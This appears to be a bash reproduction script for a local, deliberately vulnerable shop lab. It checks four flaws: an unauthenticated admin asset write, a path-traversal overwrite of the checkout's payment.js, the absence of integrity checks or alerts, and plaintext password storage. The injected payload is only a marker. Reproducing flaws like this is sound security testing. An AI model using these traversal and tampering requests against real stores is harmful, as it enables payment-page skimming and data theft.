#!/usr/bin/env bash
# Reproduce the vulnerable structure of the main branch (127.0.0.1 only, fictional data).
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24260}"
BASE_URL="http://127.0.0.1:${PORT}"
ADMIN_KEY="${LAB_ADMIN_KEY:-lab_admin_demo_key_change_me}"
NONCE="$(python3 -c 'import secrets; print(secrets.token_hex(6))')"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# call METHOD PATH OUTFILE AUTH BODY  (AUTH / BODY = "-" for none). Prints the HTTP status.
call() {
  if [[ $# -ne 5 ]]; then
    fail "call() needs 5 arguments, got $#"
  fi
  local method="$1" path="$2" out="$3" auth="$4" body="$5"
  local args=(-s -o "$out" -w '%{http_code}' -m 10 -X "$method")
  if [[ "$auth" != "-" ]]; then
    args+=(-H "Authorization: Bearer ${auth}")
  fi
  if [[ "$body" != "-" ]]; then
    args+=(-H "Content-Type: application/json" --data-binary "$body")
  fi
  curl "${args[@]}" "${BASE_URL}${path}" || true
}

expect_code() {
  if [[ $# -ne 3 ]]; then
    fail "expect_code() needs 3 arguments, got $#"
  fi
  if [[ "$1" != "$2" ]]; then
    fail "$3: expected HTTP $2, got $1"
  fi
}

# asset_body PATH CONTENT_FILE [SUFFIX] -> JSON body for PUT /api/admin/assets
asset_body() {
  python3 - "$@" <<'PY'
import json, pathlib, sys
path, src = sys.argv[1], sys.argv[2]
suffix = sys.argv[3] if len(sys.argv) > 3 else ""
print(json.dumps({"path": path, "content": pathlib.Path(src).read_text(encoding="utf-8") + suffix}))
PY
}

psql_val() {
  docker compose exec -T db psql -U postgres -d lab_shop -t -A -c "$1"
}

echo "=== [0] Waiting for ${BASE_URL}/ready (service jusnity-lab-d181-shop) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d181-shop" and d.get("db")=="ok" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  fail "jusnity-lab-d181-shop did not become ready on ${BASE_URL} (another service on this port?)"
fi

echo "=== [1] Layer 1: the asset update API accepts a write without any credentials ==="
code="$(call GET /content/notice.txt "$TMP_DIR/notice_orig.txt" - -)"
expect_code "$code" 200 "GET /content/notice.txt (original)"
printf '%s\n' "lab-notice-${NONCE}" > "$TMP_DIR/notice_new.txt"
body="$(asset_body content/notice.txt "$TMP_DIR/notice_new.txt")"
code="$(call PUT /api/admin/assets "$TMP_DIR/put1.json" - "$body")"
expect_code "$code" 200 "unauthenticated PUT content/notice.txt"
code="$(call GET /content/notice.txt "$TMP_DIR/notice_after.txt" - -)"
expect_code "$code" 200 "GET /content/notice.txt (after)"
grep -q "lab-notice-${NONCE}" "$TMP_DIR/notice_after.txt" || fail "notice was not replaced by the unauthenticated write"
# The listing endpoint of the same admin API does check the key (the update handler does not).
code="$(call GET /api/admin/assets "$TMP_DIR/list_noauth.json" - -)"
expect_code "$code" 401 "unauthenticated GET /api/admin/assets"
echo "PASS [1]: unauthenticated PUT /api/admin/assets returned 200 and the shop notice changed (the list API alone returns 401)."

alerts_before="$(psql_val "SELECT count(*) FROM security_alerts;")"

echo "=== [2] Layer 2: the same API can overwrite the payment application (path not confined) ==="
code="$(call GET /pay/payment.js "$TMP_DIR/payment_orig.js" - -)"
expect_code "$code" 200 "GET /pay/payment.js (original)"
MARK="/* lab-tamper-${NONCE} */"
body="$(asset_body "content/../pay/payment.js" "$TMP_DIR/payment_orig.js" "
${MARK} window.__labTampered = \"${NONCE}\";
")"
code="$(call PUT /api/admin/assets "$TMP_DIR/put2.json" "$ADMIN_KEY" "$body")"
expect_code "$code" 200 "PUT content/../pay/payment.js"
code="$(call GET /pay/payment.js "$TMP_DIR/payment_after.js" - -)"
expect_code "$code" 200 "GET /pay/payment.js (after)"
grep -qF "$MARK" "$TMP_DIR/payment_after.js" || fail "payment.js was not overwritten through content/../pay/payment.js"
uid_and_write="$(docker compose exec -T shop python3 -c 'import os; open("/srv/assets/pay/payment.js","a").close(); print(os.getuid())')"
if [[ -z "$uid_and_write" || "$uid_and_write" == "0" ]]; then
  fail "expected the app process (non-root) to be able to open payment.js for writing, got '${uid_and_write}'"
fi
echo "PASS [2]: the payment application was overwritten through the asset API (traversal content/../pay/), and the app user (uid ${uid_and_write}) can write it."

echo "=== [3] Layer 3: the tampered payment application is served and nothing is detected ==="
code="$(call GET /checkout "$TMP_DIR/checkout.html" - -)"
expect_code "$code" 200 "GET /checkout"
grep -q 'src="/pay/payment.js"' "$TMP_DIR/checkout.html" || fail "checkout page does not load /pay/payment.js"
if grep -qi 'integrity=' "$TMP_DIR/checkout.html"; then
  fail "checkout page unexpectedly carries an integrity attribute"
fi
code="$(call GET /pay/payment.js "$TMP_DIR/payment_served.js" - -)"
expect_code "$code" 200 "GET /pay/payment.js (served to buyers)"
grep -qF "$MARK" "$TMP_DIR/payment_served.js" || fail "tampered payment.js is not being served"
pay_body='{"card_name":"YAMADA TARO","card_number":"4111111111111111","exp":"12/30","cvc":"123","amount":3300}'
code="$(call POST /api/pay "$TMP_DIR/pay.json" - "$pay_body")"
expect_code "$code" 200 "POST /api/pay while tampered"
alerts_after="$(psql_val "SELECT count(*) FROM security_alerts;")"
if [[ "$alerts_before" != "$alerts_after" ]]; then
  fail "security_alerts changed (${alerts_before} -> ${alerts_after}); expected no detection in main"
fi
echo "PASS [3]: checkout kept loading the tampered payment.js, payment kept working, and security_alerts stayed at ${alerts_after} rows."

echo "=== [4] Layer 4: member passwords are stored as typed ==="
pw="lab-pw-${NONCE}"
email="lab.repro.${NONCE}@example.invalid"
reg_body="{\"email\":\"${email}\",\"password\":\"${pw}\",\"full_name\":\"山田 太郎\",\"postal_code\":\"000-0001\",\"address\":\"東京都サンプル区サンプル町1-1-1\",\"phone\":\"090-0000-0019\"}"
code="$(call POST /api/register "$TMP_DIR/reg.json" - "$reg_body")"
expect_code "$code" 201 "POST /api/register"
login_body="{\"email\":\"${email}\",\"password\":\"${pw}\"}"
code="$(call POST /api/login "$TMP_DIR/login.json" - "$login_body")"
expect_code "$code" 200 "POST /api/login"
plain_rows="$(psql_val "SELECT count(*) FROM members WHERE email = '${email}' AND password = '${pw}';")"
if [[ "$plain_rows" != "1" ]]; then
  fail "expected the new member's password to be stored as plaintext, got ${plain_rows} matching rows"
fi
seed_plain="$(psql_val "SELECT count(*) FROM members WHERE password LIKE '%-demo-pass';")"
if [[ "$seed_plain" != "3" ]]; then
  fail "expected 3 seed members with plaintext passwords, got ${seed_plain}"
fi
echo "PASS [4]: the registered password and all 3 seed passwords are readable as plaintext in members.password."

echo "=== Cleanup: put the original payment.js and notice back ==="
body="$(asset_body pay/payment.js "$TMP_DIR/payment_orig.js")"
code="$(call PUT /api/admin/assets "$TMP_DIR/restore1.json" "$ADMIN_KEY" "$body")"
expect_code "$code" 200 "restore payment.js"
body="$(asset_body content/notice.txt "$TMP_DIR/notice_orig.txt")"
code="$(call PUT /api/admin/assets "$TMP_DIR/restore2.json" "$ADMIN_KEY" "$body")"
expect_code "$code" 200 "restore notice.txt"

echo "ALL REPRODUCTION CHECKS PASSED"
